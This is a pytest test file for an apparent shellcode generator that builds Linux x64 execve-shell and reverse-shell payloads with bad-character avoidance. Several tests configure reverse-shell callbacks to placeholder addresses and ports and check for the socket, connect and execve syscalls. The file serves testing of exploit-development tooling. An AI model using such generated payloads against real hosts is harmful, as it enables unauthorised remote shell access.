"""End-to-end tests for the Linux x64 build pipeline."""
from __future__ import annotations

import os
import pytest

from emitrion.arch import Arch, TargetOS, TargetSpec
from emitrion.build_common import BuildResult
from emitrion.build_linux_x64 import (
    build_linux_x64,
    compose_asm_linux_x64,
    _emit_contract_md_linux_x64,
    _generate_debug_runner_linux_x64,
)
from emitrion.payload_templates.base import TemplateConfig
from emitrion.stack_alloc_linux_x64 import (
    LinuxManifestInfo,
    build_layout_linux_x64,
)
from emitrion.workflow.linux_reference import (
    IRLinuxExecveShellTemplate,
    IRLinuxReverseShellTemplate,
)


MANIFEST_DIR = os.path.join(
    os.path.dirname(os.path.dirname(__file__)),
    "manifests", "linux-x64",
)


class TestComposeAsmLinuxX64:
    def _make_config(self, **kwargs) -> TemplateConfig:
        cfg = TemplateConfig(arch="x64", **kwargs)
        cfg.target = TargetSpec(os=TargetOS.LINUX, arch=Arch.X64)
        cfg.badchars = {0x00, 0x0A, 0x0D}
        return cfg

    def test_execve_shell_compose(self):
        template = IRLinuxExecveShellTemplate()
        cfg = self._make_config()
        info = LinuxManifestInfo(
            variables=[],
            structs=[],
            strings=[("shell", 8)],
        )
        layout = build_layout_linux_x64(info)
        from emitrion.schema import Manifest, StringEntry
        manifest = Manifest(
            badchars={0x00, 0x0A, 0x0D},
            functions=[],
            strings=[StringEntry(label="shell", value="/bin/sh", method="push")],
            variables=[],
            template="ir_linux_execve_shell",
            arch="x64",
            os="linux",
        )
        asm = compose_asm_linux_x64(manifest, layout, "test.yaml", template, cfg)
        assert "[BITS 64]" in asm
        assert "linux-x64" in asm
        assert "syscall" in asm
        assert "_start:" in asm

    def test_reverse_shell_compose(self):
        template = IRLinuxReverseShellTemplate()
        cfg = self._make_config(lhost="10.0.0.1", lport=8080)
        info = LinuxManifestInfo(
            variables=["sockfd", "conn_ret"],
            structs=[("sockaddr_in", 16)],
            strings=[("shell", 8)],
        )
        layout = build_layout_linux_x64(info)
        from emitrion.schema import Manifest, StringEntry, VariableEntry
        manifest = Manifest(
            badchars={0x00, 0x0A, 0x0D},
            functions=[],
            strings=[StringEntry(label="shell", value="/bin/sh", method="push")],
            variables=[VariableEntry(name="sockfd"), VariableEntry(name="conn_ret")],
            template="ir_linux_reverse_shell",
            arch="x64",
            os="linux",
        )
        asm = compose_asm_linux_x64(manifest, layout, "test.yaml", template, cfg)
        assert asm.count("syscall") >= 6
        assert "sub  rsp" in asm

    def test_no_framework_stubs(self):
        template = IRLinuxExecveShellTemplate()
        cfg = self._make_config()
        info = LinuxManifestInfo(variables=[], structs=[], strings=[("shell", 8)])
        layout = build_layout_linux_x64(info)
        from emitrion.schema import Manifest, StringEntry
        manifest = Manifest(
            badchars={0x00, 0x0A, 0x0D},
            functions=[],
            strings=[StringEntry(label="shell", value="/bin/sh", method="push")],
            variables=[],
            template="ir_linux_execve_shell",
            arch="x64",
            os="linux",
        )
        asm = compose_asm_linux_x64(manifest, layout, "test.yaml", template, cfg)
        assert "PEB" not in asm
        assert "get_first_ldr" not in asm
        assert "resolve_export" not in asm
        assert "LoadLibraryA" not in asm
        assert "gs:" not in asm


class TestBuildLinuxX64EndToEnd:
    def test_execve_shell_manifest(self):
        path = os.path.join(MANIFEST_DIR, "execve_shell_x64.yaml")
        result = build_linux_x64(path, assemble=False)
        assert isinstance(result, BuildResult)
        assert result.asm is not None
        assert "syscall" in result.asm
        assert "[BITS 64]" in result.asm
        assert result.contract_md is not None
        assert "Linux x64" in result.contract_md
        assert result.debug_runner is not None
        assert "mmap" in result.debug_runner
        assert result.shellcode_bytes is None

    def test_reverse_shell_manifest(self):
        path = os.path.join(MANIFEST_DIR, "revshell_x64.yaml")
        cfg = TemplateConfig(lhost="192.168.1.100", lport=9001)
        result = build_linux_x64(path, config=cfg, assemble=False)
        assert isinstance(result, BuildResult)
        assert result.asm.count("syscall") >= 6
        assert result.contract_md is not None
        assert "sockaddr_in" in result.contract_md
        assert result.debug_runner is not None

    def test_wrong_arch_raises(self, tmp_path):
        p = tmp_path / "bad.yaml"
        p.write_text(
            "arch: x86\nos: linux\n"
            "template: ir_linux_execve_shell\n"
            "badchars: ['00']\n"
        )
        with pytest.raises(ValueError, match="x64"):
            build_linux_x64(str(p), assemble=False)

    def test_wrong_os_raises(self, tmp_path):
        p = tmp_path / "bad.yaml"
        p.write_text(
            "arch: x64\nos: windows\n"
            "template: ir_run_command\n"
            "badchars: ['00']\n"
        )
        with pytest.raises(ValueError, match="Linux"):
            build_linux_x64(str(p), assemble=False)

    def test_extra_badchars_merged(self):
        path = os.path.join(MANIFEST_DIR, "execve_shell_x64.yaml")
        result = build_linux_x64(path, assemble=False, extra_badchars={0x20, 0x25})
        assert result.asm is not None

    def test_auto_derives_variables(self):
        path = os.path.join(MANIFEST_DIR, "revshell_x64.yaml")
        cfg = TemplateConfig(lhost="10.0.0.1", lport=4444)
        result = build_linux_x64(path, config=cfg, assemble=False)
        assert result.layout is not None
        layout = result.layout
        layout.slot("sockfd")
        layout.slot("conn_ret")

    def test_auto_derives_strings(self):
        path = os.path.join(MANIFEST_DIR, "execve_shell_x64.yaml")
        result = build_linux_x64(path, assemble=False)
        assert result.layout is not None
        result.layout.slot("shell")


class TestDebugRunnerLinuxX64:
    def test_contains_mmap_runner(self):
        runner = _generate_debug_runner_linux_x64("xor eax, eax\nsyscall")
        assert "mmap" in runner
        assert "PROT_EXEC" in runner
        assert "GDB" in runner
        assert "keystone" in runner

    def test_no_windows_apis(self):
        runner = _generate_debug_runner_linux_x64("xor eax, eax")
        assert "VirtualAlloc" not in runner
        assert "CreateThread" not in runner
        assert "WinDbg" not in runner


class TestContractLinuxX64:
    def test_contains_syscall_table(self):
        template = IRLinuxReverseShellTemplate()
        cfg = TemplateConfig(lhost="10.0.0.1", lport=4444, arch="x64")
        cfg.target = TargetSpec(os=TargetOS.LINUX, arch=Arch.X64)
        cfg.badchars = {0x00}
        info = LinuxManifestInfo(
            variables=["sockfd", "conn_ret"],
            structs=[("sockaddr_in", 16)],
            strings=[("shell", 8)],
        )
        layout = build_layout_linux_x64(info)
        from emitrion.schema import Manifest
        manifest = Manifest(
            badchars={0x00},
            functions=[],
            strings=[],
            variables=[],
            template="ir_linux_reverse_shell",
            arch="x64",
            os="linux",
        )
        md = _emit_contract_md_linux_x64(manifest, layout, template, cfg)
        assert "Syscall Table" in md
        assert "socket" in md
        assert "connect" in md
        assert "execve" in md
        assert "GDB" in md

    def test_contains_gdb_cheatsheet(self):
        template = IRLinuxExecveShellTemplate()
        cfg = TemplateConfig(arch="x64")
        cfg.target = TargetSpec(os=TargetOS.LINUX, arch=Arch.X64)
        cfg.badchars = {0x00}
        info = LinuxManifestInfo(variables=[], structs=[], strings=[("shell", 8)])
        layout = build_layout_linux_x64(info)
        from emitrion.schema import Manifest
        manifest = Manifest(
            badchars={0x00},
            functions=[],
            strings=[],
            variables=[],
            template="ir_linux_execve_shell",
            arch="x64",
            os="linux",
        )
        md = _emit_contract_md_linux_x64(manifest, layout, template, cfg)
        assert "GDB Cheatsheet" in md
        assert "b *<addr>" in md
        assert "$rax" in md
        assert "WinDbg" not in md


class TestBuildRoutingFromCLI:
    """Verify that build.build() routes Linux manifests correctly."""

    def test_linux_manifest_routes_to_linux_builder(self):
        from emitrion.build import build
        path = os.path.join(MANIFEST_DIR, "execve_shell_x64.yaml")
        result = build(path, assemble=False)
        assert isinstance(result, BuildResult)
        assert "linux-x64" in result.asm
        assert "PEB" not in result.asm
